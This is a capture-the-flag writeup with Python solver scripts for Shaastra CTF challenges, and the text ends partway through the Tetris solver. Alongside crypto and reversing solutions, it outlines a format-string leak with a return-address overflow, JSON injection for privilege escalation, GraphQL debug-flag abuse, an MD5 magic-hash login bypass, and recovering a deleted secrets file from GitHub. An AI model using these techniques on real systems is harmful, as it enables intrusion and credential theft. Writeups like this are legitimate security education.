# Shaastra CTF — Concise Submission Writeups

**Team Name:** SOLO  
**Lead:** Dilip Sahu  
**Email:** DILIPSAHUOP@gmail.com  

---

## 1. `osint/Git World` (20 pts)
- **Hint & Why:** A git repository (`gitquestion`) split the flag across commits and branches rather than keeping it in `HEAD`.
- **Script & Method:** A Python script (`solve.py`) invoked `git -C` via `subprocess` to extract part 1 from `9033644:msg.txt`, part 2 from the `%an` author field of commit `5f1fc36`, and part 3 from `side:flag.txt`, then concatenated them.
- **Flag:** `Shaastra{m@ster_!n_g1t_commit}`

## 2. `crypto/Time Capsule` (22 pts)
- **Hint & Why:** `note.txt` leaked the sealing time (`28 Nov 2026, 11:47 PM` IST, Chennai), while `capsule.py` derived the AES-128-CBC key from the millisecond Unix timestamp (`SHA256(str(moment))[:16]`). A 1-minute window has only 60,000 milliseconds.
- **Script & Method:** A Python brute-force script (`solve.py`) iterated all 60,000 ms offsets in `23:47 IST`, decrypted `capsule.bin`, checked PKCS#7 padding, and matched `Shaastra{` at `moment=1795889870721`.
- **Flag:** `Shaastra{time.is.not.a.secret.key.2b9f}`

## 3. `misc/Labyrinth`
- **Hint & Why:** The TCP maze (`34.14.161.157:5002`) accepted `w/s/a/d` moves and placed deterministic trap cells that ended the connection on entry.
- **Script & Method:** A Python socket DFS script (`solve.py`) tracked `(x, y)` coordinates, backtracked from dead ends, recorded trap coordinates across reconnects, and reached the exit along `ddssssddddddssddddssssss` at `(12, 12)`.
- **Flag:** `Shaastra{y0u_3sc4p3d_th3_gl4d3_n0w_run_m4z3_runn3r}`

## 4. `crypto/Constant Time` (151 pts)
- **Hint & Why:** `ctaes.py` dropped $GF(2^8)$ inversion from `sbox(x)`, leaving only the affine transform. Without nonlinearity, ECB encryption becomes $E_K(P) = A \cdot P \oplus \Delta_K$, where $\Delta_K$ is constant for a fixed key.
- **Script & Method:** A Python algebraic script (`solve.py`) computed $\Delta_K = E_K(P_0) \oplus E_0(P_0)$ from known plaintext `memo.txt` and `memo.txt.enc`, verified it across all memo blocks, and decrypted `vault.txt.enc` using `decrypt_block(C ^ delta, rk0)`.
- **Flag:** `Shaastra{no.inverse.no.nonlinearity.no.secret.a6d3}`

## 5. `crypto/Quorum` (152 pts)
- **Hint & Why:** Although 3-of-5 Shamir Secret Sharing hides $f(0)$ from 2 shares, `quorum.py` sampled non-constant coefficients via `1 + secrets.randbelow(255)`, guaranteeing $a_1 \neq 0$ and $a_2 \neq 0$ across 1,080 hourly redeals.
- **Script & Method:** A Python elimination script (`solve.py`) precomputed the $GF(2^8)$ multiplication table and, for each of the 32 key bytes, tested all 256 guesses against Meera's (`x=2`) and Kabir's (`x=5`) shares, ruling out any guess implying $a_1 = 0$ or $a_2 = 0$. Each byte reduced to a single valid value, decrypting `vault.enc`.
- **Flag:** `Shaastra{never.zero.is.never.random.c58e}`

## 6. `misc/Torsion` (270 pts)
- **Hint & Why:** `torsion.bf` runs 128 reversible steps mod $251$ on 32 input bytes; its self-modifying multiplier (`g[10][8]`) and operator (`g[11][4]`) depend only on the previous step's output, while the keystream reads unmodified rows.
- **Script & Method:** A Python symbolic tracer first linearized the Befunge loop to extract the exact arithmetic formula. Then `solve.py` decoded the target from rows 2–3, precomputed the 128 keystream values, inverted all 128 steps in reverse (`k = 127..0`) via modular inverse mod $251$, and verified `Correct!` with `befunge.py`.
- **Flag:** `Shaastra{s3lf_r3wr1t1ng_0pc0d3s}`

## 7. `misc/Bananino` (154 pts)
- **Hint & Why:** Disassembly (`objdump`) of `bananino` showed a 12-character `[A-Z0-9]` license check enforcing `(3*k[i] + k[i+1]) & 0xff == rodata[0x2020+i]` and `XOR(k) == 0x09`. Fixing `k[0]` uniquely determines `k[1..11]`.
- **Script & Method:** A Python keygen script (`solve.py`) read the target bytes at `0x2020`, enumerated the 36 valid characters for `k[0]`, recovered `R3V3RS3M4NGO`, and piped it to `./bananino` via `subprocess` to print the flag.
- **Flag:** `Shaastra{k3y_g3n_m4k3s_m3_d1zzy}`

## 8. `osint/Judgment Day` (162 pts)
- **Hint & Why:** `resume.pdf` linked to `github.com/Dave-Synthmort` and gave his birth date (`29 Aug 1997`). Repo `genesis` had `vault.py` (`DDMMYYYY` key) and a closed PR (`pulls/1`) whose deleted branch `local-config` remained accessible through GitHub's commits API.
- **Script & Method:** Python and `curl` queries against GitHub's events and PR commits APIs recovered the deleted `.env` containing `TECHCOM_RELEASE_KEY=sealed:...`. `solve.py` re-implemented `PBKDF2-SHA256` + SHA-256 CTR + HMAC decryption with key `29081997`.
- **Flag:** `Shaastra{end.of.the.world.secret}`

## 9. `web/Laggy Tetris` (318 pts)
- **Hint & Why:** `main.rs` and `lib.rs` revealed `/api/start` leaks four 52-bit `xorshift128+` outputs (`scores`), exposing 208 bits for a 128-bit PRNG state.
- **Script & Method:** A Python Z3 + heuristic solver (`solve.py`) solved the 128-bit `xorshift128+` state with Z3 `BitVec(64)`, verified it against `deal`, planned a 50-line win in 8 windows using a Python port of the Rust engine + Pierre Dellacherie scoring, waited out the lag windows, and posted to `/api/play`.
- **Flag:** `Shaastra{n3v3r_g0nn4_g1v3_y0u_4n_I_p13c3}`

## 10. `pwn/DYnasty` (222 pts)
- **Hint & Why:** Disassembly of `DYnasty` (`objdump`, `checksec`) showed PIE enabled, no stack canary, a `printf(buf)` format string bug, and an unbounded `scanf("%s", buf)` overflow in `_Z4vulnv`, plus a win function `_Z2pfv` (`0x1169`).
- **Script & Method:** A Python `socket` script (`solve.py`) sent `%15$p` on the first input to leak `main+9` (`0x120c`) and compute `pie_base`, then overflowed 72 bytes + `ret` gadget (`0x117e`) + `_Z2pfv` (`0x1169`) on the second input.
- **Flag:** `Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}`

## 11. `web/404` (195 pts)
- **Hint & Why:** `index.html` and `triage.js` showed `POST /api/report` builds raw JSON unescaped, allowing duplicate-key JSON injection (`hi","visibility":"internal`) to escalate to `staff.vault` (`X-Vault`). Unlocking `/api/vault/unhide` required calling `/api/vault/ruin` on two teams.
- **Script & Method:** A Python `requests` script (`solve.py`) authenticated with `X-Team-Token`, injected `"visibility":"internal"` to obtain `X-Vault`, ruined two unruined teams from `/api/vault/snapshot`, and called `POST /api/vault/unhide`.
- **Flag:** `Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}`

## 12. `web/Aetherion Dynamics` (182 pts)
- **Hint & Why:** The prompt hinted at leftover developer features; endpoint probing hit `/graphql` with introspection enabled, exposing `updateMetadata` (whitelisting `debug_mode`), `promoteToManager` ("Manager or in Debug Mode"), and `companySecret`.
- **Script & Method:** A Python `requests.Session` script (`solve.py`) executed three GraphQL calls: set `debug_mode: true` via `updateMetadata`, called `promoteToManager`, and queried `companySecret`.
- **Flag:** `Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}`

## 13. `osint/Every Clue Counts` (136 pts — In Progress / Unverified)
- **Hint & Why:** `"Expect More. Pay Less"` identifies Target, and `Rec#: 0-1375-0044-9281` combined with winter items (`Winter Gloves, Lip Balm, Deep Moisturizer`) pointed to store `T-1375` (`Mpls Nicollet Mall`, `900 Nicollet Mall, Minneapolis, MN`).
- **Script & Method:** Python scripts queried Target's `store_location_v1` API (`redsky.target.com`) for all 1–4 digit substrings of `0137500449281` and reverse-geocoded `900 Nicollet Mall` via OpenStreetMap Nominatim (`Target Plaza III` / `Target Plaza South`).
- **Status:** `Shaastra{NICOLLET_MALL}` and `Shaastra{MPLS_NICOLLET_MALL}` were rejected; remaining candidates (`TARGET_PLAZA`, `TARGET_PLAZA_SOUTH`, `TARGET_PLAZA_III`, etc.) were not verified against the scoreboard.

## 14. Additional Workspace Artifacts (Pre-existing / Investigative)
- **`pwn` (`34.14.161.157:5001`) — `solve_pwn.py`:** Python `socket` script sending 76-byte padding + little-endian `1337` (`0x539`) to overwrite an `access_level` stack variable and scan the response for `Shaastra{...}` (not executed/logged in `flags.txt` in this session).
- **`web` (`34.14.161.157:8084`) — `solve.py`:** Python `requests` + `BeautifulSoup` script testing MD5 `0e...` magic-hash password candidates (`240610708`, `QNKCDZO`, `aabg7XSs`, `aabC9RqS`) against a PHP login form (no flag logged in `flags.txt` in this session).
- **`forensics` (`disk_image.img` / `recovered/`) — `recover_files.py`:** Python disk/ext4 inspection and file recovery scripts extracting user files into `/work/recovered/`, including `recovered/Pictures/flag` (HEIF image) and `flag_thumb.jpg` (no flag extracted/logged in `flags.txt` in this session).


---

# Appendix: Solution Scripts


## 1. osint/Git World — solve.py

```python
#!/usr/bin/env python3
import re
import subprocess


def git(repo: str, *args: str) -> str:
    return subprocess.check_output(["git", "-C", repo, *args], text=True)


def main():
    repo = "/work/osint/git_world/gitquestion"
    p1_diff = git(repo, "show", "9033644:msg.txt")
    p1 = re.search(r"Shaastra\{[^\s]+", p1_diff).group(0)

    p2 = git(repo, "show", "-s", "--format=%an", "5f1fc36").strip()

    p3_file = git(repo, "show", "side:flag.txt")
    p3 = re.search(r"_[^\s]+\}", p3_file).group(0)

    flag = p1 + p2 + p3
    print(flag)


if __name__ == "__main__":
    main()
```


## 2. crypto/Time Capsule — solve.py

```python
#!/usr/bin/env python3
import datetime
import hashlib
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad


def main():
    data = open("/work/crypto/time_capsule/capsule.bin", "rb").read()
    iv, ct = data[:16], data[16:]

    # 28 Nov 2026, 11:47 PM IST (Chennai, UTC+05:30)
    ist = datetime.timezone(datetime.timedelta(hours=5, minutes=30))
    start_dt = datetime.datetime(2026, 11, 28, 23, 47, 0, tzinfo=ist)
    start_ms = int(start_dt.timestamp() * 1000)

    for offset in range(60_000):
        moment = start_ms + offset
        key = hashlib.sha256(str(moment).encode()).digest()[:16]
        pt_padded = AES.new(key, AES.MODE_CBC, iv).decrypt(ct)
        try:
            pt = unpad(pt_padded, 16)
        except ValueError:
            continue
        if b"Shaastra{" in pt:
            print(f"moment={moment} (offset={offset}ms)")
            print(pt.decode("utf-8", errors="replace"))
            return

    print("Not found in 23:47 IST window")


if __name__ == "__main__":
    main()
```


## 3. misc/Labyrinth — solve.py

```python
#!/usr/bin/env python3
import socket
import sys

sys.setrecursionlimit(10000)

HOST = "34.14.161.157"
PORT = 5002

DIRS = [
    ("d", 1, 0, "a"),
    ("w", 0, -1, "s"),
    ("s", 0, 1, "w"),
    ("a", -1, 0, "d"),
]


def recv_until_prompt(sock):
    buf = b""
    while not buf.endswith(b"Move> "):
        chunk = sock.recv(4096)
        if not chunk:
            return buf.decode(errors="replace"), True
        buf += chunk
        if b"{" in buf and b"}" in buf:
            return buf.decode(errors="replace"), True
    return buf.decode(errors="replace"), False


def dfs(sock, x, y, visited, traps, path):
    visited.add((x, y))
    for move, dx, dy, back in DIRS:
        nx, ny = x + dx, y + dy
        if (nx, ny) in visited or (nx, ny) in traps:
            continue

        sock.sendall((move + "\n").encode())
        resp, done = recv_until_prompt(sock)

        if "trapped" in resp.lower():
            print(f"[TRAP] at ({nx}, {ny}) via {''.join(path) + move}: {resp.strip()}")
            traps.add((nx, ny))
            return "TRAP"

        if done or ("Moved." not in resp and "Blocked" not in resp):
            print(f"\n[!] At ({nx}, {ny}) via {''.join(path) + move}:\n{resp}")
            return "FOUND"

        if "Blocked" in resp:
            visited.add((nx, ny))
            continue

        path.append(move)
        res = dfs(sock, nx, ny, visited, traps, path)
        if res in ("FOUND", "TRAP"):
            return res
        path.pop()

        sock.sendall((back + "\n").encode())
        _, done = recv_until_prompt(sock)
        if done:
            return "TRAP"

    return "DEAD_END"


def main():
    traps = set()
    for attempt in range(25):
        with socket.create_connection((HOST, PORT), timeout=15) as sock:
            banner, _ = recv_until_prompt(sock)
            if attempt == 0:
                print(banner, end="")
            res = dfs(sock, 0, 0, set(), traps, [])
            if res == "FOUND":
                return
            if res == "DEAD_END":
                print("Explored all reachable non-trap cells without finding flag.")
                return


if __name__ == "__main__":
    main()
```


## 4. crypto/Constant Time — solve.py

```python
#!/usr/bin/env python3
import os
from ctaes import expand_key, encrypt_block, decrypt_block


def xor_bytes(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))


def main():
    here = os.path.dirname(os.path.abspath(__file__))
    memo = open(os.path.join(here, "memo.txt"), "rb").read()
    memo_enc = open(os.path.join(here, "memo.txt.enc"), "rb").read()
    vault_enc = open(os.path.join(here, "vault.txt.enc"), "rb").read()

    rk0 = expand_key(b"\x00" * 16)
    delta = xor_bytes(memo_enc[:16], encrypt_block(memo[:16], rk0))

    # Verify against all blocks of memo.txt.enc
    dec_memo = b"".join(
        decrypt_block(xor_bytes(memo_enc[i:i + 16], delta), rk0)
        for i in range(0, len(memo_enc), 16)
    )
    pad = dec_memo[-1]
    assert dec_memo[:-pad] == memo, "Memo verification failed!"

    dec_vault = b"".join(
        decrypt_block(xor_bytes(vault_enc[i:i + 16], delta), rk0)
        for i in range(0, len(vault_enc), 16)
    )
    vpad = dec_vault[-1]
    vault_pt = dec_vault[:-vpad].decode("utf-8", errors="replace")
    print(vault_pt)


if __name__ == "__main__":
    main()
```


## 5. crypto/Quorum — solve.py

```python
#!/usr/bin/env python3
import csv
import itertools
import os
from quorum import gmul, unseal


def load_shares(path):
    rows = []
    with open(path, newline="") as f:
        r = csv.DictReader(f)
        for row in r:
            rows.append((int(row["hour"]), int(row["x"]), bytes.fromhex(row["share"])))
    return rows


def main():
    here = os.path.dirname(os.path.abspath(__file__))
    meera = load_shares(os.path.join(here, "shares_meera.csv"))
    kabir = load_shares(os.path.join(here, "shares_kabir.csv"))
    vault = open(os.path.join(here, "vault.enc"), "rb").read()

    assert len(meera) == len(kabir)
    x1 = meera[0][1]
    x2 = kabir[0][1]
    x1_sq = gmul(x1, x1)
    x2_sq = gmul(x2, x2)

    # Precompute GF(2^8) multiplication table
    mul = [[gmul(a, b) for b in range(256)] for a in range(256)]

    candidates_per_byte = []
    for byte_idx in range(32):
        pairs = [(m[2][byte_idx], k[2][byte_idx]) for m, k in zip(meera, kabir)]
        valid_k = []
        for k in range(256):
            ok = True
            for y1, y2 in pairs:
                d1 = y1 ^ k
                d2 = y2 ^ k
                # a1 == 0 <=> d1 * x2^2 == d2 * x1^2
                # a2 == 0 <=> d1 * x2 == d2 * x1
                if mul[d1][x2_sq] == mul[d2][x1_sq] or mul[d1][x2] == mul[d2][x1]:
                    ok = False
                    break
            if ok:
                valid_k.append(k)
        candidates_per_byte.append(valid_k)

    counts = [len(c) for c in candidates_per_byte]
    print("Candidate counts per byte:", counts)

    for combo in itertools.product(*candidates_per_byte):
        key = bytes(combo)
        try:
            pt = unseal(vault, key).decode()
            print("Key:", key.hex())
            print("Vault:", pt)
            return
        except ValueError:
            continue
    print("No valid key found.")


if __name__ == "__main__":
    main()
```


## 6. misc/Torsion — solve.py

```python
#!/usr/bin/env python3
import os
import befunge


def main():
    here = os.path.dirname(os.path.abspath(__file__))
    src = open(os.path.join(here, "torsion.bf")).read()
    g = befunge.load(src)

    # Target bytes encoded in rows 2 and 3 (columns 1..32)
    state = [(g[2][i + 1] - 65) * 16 + (g[3][i + 1] - 65) for i in range(32)]

    # Compute the deterministic keystream s_k for k = 0..127
    s = 3 * 5 * 9 + 2  # 137
    s_vals = []
    for k in range(128):
        i = k % 32
        y_src = (s % 3) + ((s % 3) // 2) + 6
        x_src = (s + i * 3 + (k // 32)) % 79
        s = (s * 7 + g[y_src][x_src]) % 251
        s_vals.append(s)

    C = (((((((9 * 9) + 5) * 9) + 3) * 9) + 7) * 9) + 1

    # Invert the 128 self-modifying steps in reverse order
    for k in range(127, -1, -1):
        i = k % 32
        if k == 0:
            mult = 3
            sign = 1
        else:
            prev_out = state[(k - 1) % 32]
            mult = (prev_out % 9) + 1
            sign = 1 if (prev_out % 2 == 0) else -1

        prev_v = state[(i - 1) % 32]
        next_v = state[(i + 1) % 32]
        inv_m = pow(mult, -1, 251)
        state[i] = ((state[i] - sign * prev_v * next_v - s_vals[k] - C) * inv_m) % 251

    flag = bytes(state).decode("ascii")
    res = befunge.run(src, flag)
    assert res.strip() == "Correct!", f"Unexpected output: {res!r}"
    print(flag)


if __name__ == "__main__":
    main()
```


## 7. misc/Bananino — solve.py

```python
#!/usr/bin/env python3
import os
import string
import subprocess


def main():
    here = os.path.dirname(os.path.abspath(__file__))
    bin_path = os.path.join(here, "bananino")
    with open(bin_path, "rb") as f:
        elf = f.read()

    # In PIE ELF with standard 0x1000 alignment, file offset == vaddr for .rodata (0x2020, 0x2040)
    target = elf[0x2020:0x2020 + 11]
    allowed = set((string.ascii_uppercase + string.digits).encode())

    found_key = None
    for c0 in sorted(allowed):
        key = [c0]
        ok = True
        for i in range(11):
            nxt = (target[i] - 3 * key[i]) & 0xFF
            if nxt not in allowed:
                ok = False
                break
            key.append(nxt)
        if not ok:
            continue
        x = 0
        for b in key:
            x ^= b
        if x == 0x09:
            found_key = bytes(key).decode()
            break

    assert found_key is not None, "No valid key found!"
    print("Key:", found_key)

    res = subprocess.run(
        [bin_path],
        input=found_key + "\n",
        capture_output=True,
        text=True,
        check=True,
    )
    print(res.stdout.strip())


if __name__ == "__main__":
    main()
```


## 8. osint/Judgment Day — solve.py

```python
#!/usr/bin/env python3
import hashlib
import hmac

SALT = b"genesis/techcom"
ROUNDS = 200_000
BLOB = "sealed:1997082902140000d2a6c0de008849eae297b2ef60329a83ba6c300ea10642924b01e9c36f2d7d0376257c897b13a44d203382ae2da68c471d65bdee1e"
KEY = "29081997"  # Born 29 Aug 1997 / DAY_ZERO 1997-08-29


def _keys(key: str) -> tuple[bytes, bytes]:
    k = hashlib.pbkdf2_hmac("sha256", key.encode(), SALT, ROUNDS, dklen=64)
    return k[:32], k[32:]


def _stream(enc: bytes, nonce: bytes, n: int) -> bytes:
    out = b""
    ctr = 0
    while len(out) < n:
        out += hashlib.sha256(enc + nonce + ctr.to_bytes(4, "big")).digest()
        ctr += 1
    return out[:n]


def unseal(blob: str, key: str) -> str:
    raw = bytes.fromhex(blob.removeprefix("sealed:"))
    nonce, ct, tag = raw[:12], raw[12:-16], raw[-16:]
    enc, mac = _keys(key)
    if not hmac.compare_digest(tag, hmac.new(mac, nonce + ct, "sha256").digest()[:16]):
        raise ValueError("bad key")
    return bytes(a ^ b for a, b in zip(ct, _stream(enc, nonce, len(ct)))).decode()


if __name__ == "__main__":
    print(unseal(BLOB, KEY))
```


## 9. web/Laggy Tetris — solve.py

```python
#!/usr/bin/env python3
import sys
import time
from collections import deque
import requests
import z3

TARGET_URL = "http://34.100.195.217:8081"
W, H = 10, 20
TARGET_LINES = 50
MAX_WINDOWS = 15
MAX_ACTIONS = 64
GARBAGE_EVERY = 2
OPENING_BAGS = 6
WINDOW_MS = 2000
PIECES = b"IJLOSTZ"
MASK64 = (1 << 64) - 1


class Rng:
    def __init__(self, s0: int, s1: int):
        self.s = [s0 & MASK64, s1 & MASK64]

    def next(self) -> int:
        s1 = self.s[0]
        s0 = self.s[1]
        self.s[0] = s0
        s1 ^= (s1 << 23) & MASK64
        self.s[1] = (s1 ^ s0 ^ (s1 >> 18) ^ (s0 >> 5)) & MASK64
        return (self.s[1] + s0) & MASK64

    def below(self, n: int) -> int:
        return ((self.next() >> 11) * n) >> 53

    def clone(self) -> "Rng":
        return Rng(self.s[0], self.s[1])


def recover_rng_state(scores: list[int], deal: str | None = None) -> Rng:
    s0_init = z3.BitVec("s0", 64)
    s1_init = z3.BitVec("s1", 64)
    s0, s1 = s0_init, s1_init
    solver = z3.Solver()
    for sc in scores:
        t1 = s0
        t0 = s1
        s0 = t0
        t1 = t1 ^ (t1 << 23)
        s1 = t1 ^ t0 ^ z3.LShR(t1, 18) ^ z3.LShR(t0, 5)
        out = s1 + t0
        solver.add(z3.LShR(out, 12) == sc)
    # Enumerate until deal matches (usually unique on first model)
    while solver.check() == z3.sat:
        m = solver.model()
        a = m[s0_init].as_long()
        b = m[s1_init].as_long()
        rng = Rng(a, b)
        got_scores = [rng.next() >> 12 for _ in range(len(scores))]
        assert got_scores == scores
        if deal is None:
            return rng
        # Verify against deal
        r_test = rng.clone()
        q = []
        for _ in range(OPENING_BAGS):
            q.extend(bag(r_test))
        got_deal = "".join(chr(PIECES[k]) for k in q)
        if got_deal == deal:
            return rng
        solver.add(z3.Or(s0_init != a, s1_init != b))
    raise RuntimeError("Failed to recover RNG state")


def base_cells(kind: int):
    if kind == 0:
        return [(0, 1), (1, 1), (2, 1), (3, 1)], 4
    elif kind == 1:
        return [(0, 0), (0, 1), (1, 1), (2, 1)], 3
    elif kind == 2:
        return [(2, 0), (0, 1), (1, 1), (2, 1)], 3
    elif kind == 3:
        return [(1, 0), (2, 0), (1, 1), (2, 1)], 4
    elif kind == 4:
        return [(1, 0), (2, 0), (0, 1), (1, 1)], 3
    elif kind == 5:
        return [(1, 0), (0, 1), (1, 1), (2, 1)], 3
    else:
        return [(0, 0), (1, 0), (1, 1), (2, 1)], 3


def cells_table():
    tbl = []
    for k in range(7):
        base, n = base_cells(k)
        rots = []
        for rot in range(4):
            c = list(base)
            if k != 3:
                for _ in range(rot):
                    c = [(n - 1 - p[1], p[0]) for p in c]
            rots.append(c)
        tbl.append(rots)
    return tbl


CELLS = cells_table()

KICK_JLSTZ = [
    [(0, 0), (-1, 0), (-1, 1), (0, -2), (-1, -2)],
    [(0, 0), (1, 0), (1, 1), (0, -2), (1, -2)],
    [(0, 0), (1, 0), (1, -1), (0, 2), (1, 2)],
    [(0, 0), (1, 0), (1, -1), (0, 2), (1, 2)],
    [(0, 0), (1, 0), (1, 1), (0, -2), (1, -2)],
    [(0, 0), (-1, 0), (-1, 1), (0, -2), (-1, -2)],
    [(0, 0), (-1, 0), (-1, -1), (0, 2), (-1, 2)],
    [(0, 0), (-1, 0), (-1, -1), (0, 2), (-1, 2)],
]
KICK_I = [
    [(0, 0), (-2, 0), (1, 0), (-2, -1), (1, 2)],
    [(0, 0), (-1, 0), (2, 0), (-1, 2), (2, -1)],
    [(0, 0), (-1, 0), (2, 0), (-1, 2), (2, -1)],
    [(0, 0), (2, 0), (-1, 0), (2, 1), (-1, -2)],
    [(0, 0), (2, 0), (-1, 0), (2, 1), (-1, -2)],
    [(0, 0), (1, 0), (-2, 0), (1, -2), (-2, 1)],
    [(0, 0), (1, 0), (-2, 0), (1, -2), (-2, 1)],
    [(0, 0), (-2, 0), (1, 0), (-2, -1), (1, 2)],
]


def bag(rng: Rng) -> list[int]:
    b = [0, 1, 2, 3, 4, 5, 6]
    for i in range(6, 0, -1):
        j = rng.below(i + 1)
        b[i], b[j] = b[j], b[i]
    return b


class Game:
    def __init__(self, rng: Rng):
        self.board = [[0] * W for _ in range(H)]
        self.rng = rng.clone()
        self.queue = deque()
        for _ in range(OPENING_BAGS):
            self.queue.extend(bag(self.rng))
        self.cur = [0, 0, 3, 0]  # kind, rot, x, y
        self.lines = 0
        self.windows = 0
        self.garbage = 0
        self.locked = 0
        self.status = "playing"
        self.spawn()

    def spawn(self):
        if not self.queue:
            self.queue.extend(bag(self.rng))
        kind = self.queue.popleft()
        self.cur = [kind, 0, 3, 0]
        if not self.fits(self.cur):
            self.status = "lost"

    def fits(self, p) -> bool:
        k, r, px, py = p
        for cx, cy in CELLS[k][r]:
            x, y = px + cx, py + cy
            if x < 0 or x >= W or y < 0 or y >= H:
                return False
            if self.board[y][x] != 0:
                return False
        return True

    def try_move(self, dx: int, dy: int) -> bool:
        p = [self.cur[0], self.cur[1], self.cur[2] + dx, self.cur[3] + dy]
        if self.fits(p):
            self.cur = p
            return True
        return False

    def rotate(self, cw: bool):
        k, fr, px, py = self.cur
        if k == 3:
            return
        to = (fr + 1) % 4 if cw else (fr + 3) % 4
        idx = fr * 2 + (0 if cw else 1)
        tbl = KICK_I if k == 0 else KICK_JLSTZ
        for kx, ky in tbl[idx]:
            p = [k, to, px + kx, py - ky]
            if self.fits(p):
                self.cur = p
                return

    def lock(self):
        self.locked += 1
        k, r, px, py = self.cur
        for cx, cy in CELLS[k][r]:
            self.board[py + cy][px + cx] = k + 1
        new_board = [row for row in self.board if not all(c != 0 for c in row)]
        cleared = H - len(new_board)
        if cleared:
            self.board = [[0] * W for _ in range(cleared)] + new_board
        self.lines += cleared
        if self.lines >= TARGET_LINES:
            self.status = "won"
            return
        self.spawn()

    def add_garbage(self):
        hole = self.rng.below(W)
        if any(c != 0 for c in self.board[0]):
            self.status = "lost"
            return
        self.board = self.board[1:] + [[0 if x == hole else 8 for x in range(W)]]
        self.garbage += 1
        if not self.fits(self.cur):
            p = [self.cur[0], self.cur[1], self.cur[2], self.cur[3] - 1]
            if self.fits(p):
                self.cur = p
            else:
                self.status = "lost"

    def act(self, ch: str):
        if self.status != "playing":
            return
        if ch == "L":
            self.try_move(-1, 0)
        elif ch == "R":
            self.try_move(1, 0)
        elif ch == "X":
            self.rotate(True)
        elif ch == "Z":
            self.rotate(False)
        elif ch == "D":
            self.try_move(0, 1)
        elif ch == "H":
            while self.try_move(0, 1):
                pass
            self.lock()

    def end_window(self):
        if self.status != "playing":
            return
        if not self.try_move(0, 1):
            self.lock()
            if self.status != "playing":
                return
        self.windows += 1
        if self.windows % GARBAGE_EVERY == 0:
            self.add_garbage()
            if self.status != "playing":
                return
        if self.windows >= MAX_WINDOWS:
            self.status = "lost"

    def apply_window(self, actions: str):
        for ch in actions:
            self.act(ch)
            if self.status != "playing":
                return
        self.end_window()


def evaluate_placement(board, p, cleared: int, act_len: int, will_garbage_soon: bool) -> float:
    # Classic Pierre Dellacherie heuristics
    k, r, px, py = p
    cs = [(px + cx, py + cy) for cx, cy in CELLS[k][r]]
    # landing height (distance from bottom)
    min_y = min(y for _, y in cs)
    max_y = max(y for _, y in cs)
    landing_height = H - (min_y + max_y) / 2.0

    # row transitions
    row_trans = 0
    for y in range(H):
        row = board[y]
        prev = 1
        for x in range(W):
            cur = 1 if row[x] else 0
            if cur != prev:
                row_trans += 1
            prev = cur
        if prev == 0:
            row_trans += 1

    # col transitions & holes
    col_trans = 0
    holes = 0
    well_sums = 0
    for x in range(W):
        prev = 1
        seen_block = False
        for y in range(H):
            cur = 1 if board[y][x] else 0
            if cur != prev:
                col_trans += 1
            prev = cur
            if cur:
                seen_block = True
            elif seen_block:
                holes += 1
        if prev == 0:
            col_trans += 1

        # wells
        for y in range(H):
            if board[y][x] == 0:
                left = (x == 0) or (board[y][x - 1] != 0)
                right = (x == W - 1) or (board[y][x + 1] != 0)
                if left and right:
                    depth = 1
                    yy = y + 1
                    while yy < H and board[yy][x] == 0:
                        depth += 1
                        yy += 1
                    well_sums += depth

    score = (
        -4.500158825082766 * landing_height
        + 3.4181268101392694 * cleared
        - 3.2178882868487753 * row_trans
        - 9.348695305445199 * col_trans
        - 7.899265427351652 * holes
        - 3.3855972247263626 * well_sums
        - 0.25 * act_len
    )
    return score


def best_action_for_piece(game: Game, remaining_in_window: int) -> tuple[str, float]:
    # Generate all reachable (rot, horizontal move) -> hard drop sequences
    k, r0, x0, y0 = game.cur
    rot_seqs = [""] if k == 3 else ["", "X", "Z", "XX"]
    best_act = None
    best_score = -1e18

    for rseq in rot_seqs:
        # Simulate rotation from game.cur
        p = [k, r0, x0, y0]
        for ch in rseq:
            fr = p[1]
            cw = (ch == "X")
            to = (fr + 1) % 4 if cw else (fr + 3) % 4
            idx = fr * 2 + (0 if cw else 1)
            tbl = KICK_I if k == 0 else KICK_JLSTZ
            for kx, ky in tbl[idx]:
                cand = [k, to, p[2] + kx, p[3] - ky]
                if game.fits(cand):
                    p = cand
                    break

        # Find min/max horizontal shift
        for dx in range(-6, 7):
            hseq = ("L" * (-dx)) if dx < 0 else ("R" * dx)
            act = rseq + hseq + "H"
            if len(act) > remaining_in_window:
                continue
            q = list(p)
            step = -1 if dx < 0 else 1
            for _ in range(abs(dx)):
                cand = [q[0], q[1], q[2] + step, q[3]]
                if game.fits(cand):
                    q = cand
                else:
                    break
            # Hard drop
            while True:
                cand = [q[0], q[1], q[2], q[3] + 1]
                if game.fits(cand):
                    q = cand
                else:
                    break
            # Place on board copy
            b = [row[:] for row in game.board]
            for cx, cy in CELLS[q[0]][q[1]]:
                b[q[3] + cy][q[2] + cx] = q[0] + 1
            new_b = [row for row in b if not all(c != 0 for c in row)]
            cleared = H - len(new_b)
            if cleared:
                new_b = [[0] * W for _ in range(cleared)] + new_b
            # Immediate win check!
            if game.lines + cleared >= TARGET_LINES:
                return act, 1e18
            sc = evaluate_placement(new_b, q, cleared, len(act), False)
            if sc > best_score:
                best_score = sc
                best_act = act

    return best_act, best_score


def solve_game(rng: Rng) -> list[str]:
    g = Game(rng)
    windows = []
    cur_win = ""

    while g.status == "playing":
        rem = MAX_ACTIONS - len(cur_win)
        act, sc = best_action_for_piece(g, rem)
        if act is None:
            # Close window and continue
            windows.append(cur_win)
            g.end_window()
            cur_win = ""
            continue
        cur_win += act
        for ch in act:
            g.act(ch)
            if g.status != "playing":
                break
        if g.status == "won":
            windows.append(cur_win)
            break
        if len(cur_win) == MAX_ACTIONS:
            windows.append(cur_win)
            g.end_window()
            cur_win = ""

    return windows if g.status == "won" else []


def self_test():
    # Reference RNG vector from engine/src/lib.rs
    r = Rng(1, 2)
    assert r.next() == 8388645, "RNG vector mismatch"
    wins = 0
    for i in range(5):
        r0 = Rng(i + 100, i * 13 + 7)
        scores = [r0.clone().next() >> 12]
        r_tmp = r0.clone()
        scores = [r_tmp.next() >> 12 for _ in range(4)]
        rec = recover_rng_state(scores)
        assert rec.s == r_tmp.s
        ws = solve_game(r0)
        if ws:
            wins += 1
            print(f"Test {i}: won in {len(ws)} windows")
        else:
            print(f"Test {i}: lost")
    print(f"Self-test: {wins}/5 won")


def main():
    if "--test" in sys.argv:
        self_test()
        return

